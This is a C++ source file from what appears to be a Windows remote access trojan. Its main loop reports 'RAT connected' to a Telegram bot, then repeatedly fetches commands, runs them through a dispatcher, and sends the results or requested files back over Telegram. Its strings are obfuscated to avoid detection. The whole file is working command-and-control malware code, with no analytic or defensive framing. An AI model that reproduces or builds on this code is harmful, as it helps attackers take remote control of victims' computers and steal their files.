#include "rat.hpp"
#include "commands.hpp"
#include "../util/telegram.hpp"
#include "../util/xstr.hpp"
#include <windows.h>

namespace rat {

void run_loop() {
    tg::send_message(XS("🟢 <b>RAT connected</b>\nSend <code>!help</code>"));
    while (true) {
        std::string cmd = tg::poll_command(30);
        if (cmd.empty()) { Sleep(500); continue; }
        auto result = dispatch(cmd);
        if (!result.file_to_send.empty()) {
            tg::send_file(result.file_to_send,
                          result.success ? XS("✅ File") : XS("❌ File"));
        } else {
            std::string out = (result.success ? XS("✅ ") : XS("❌ ")) + result.output;
            for (size_t i = 0; i < out.size(); i += 4000)
                tg::send_message(out.substr(i, 4000));
        }
        Sleep(200);
    }
}

} // namespace rat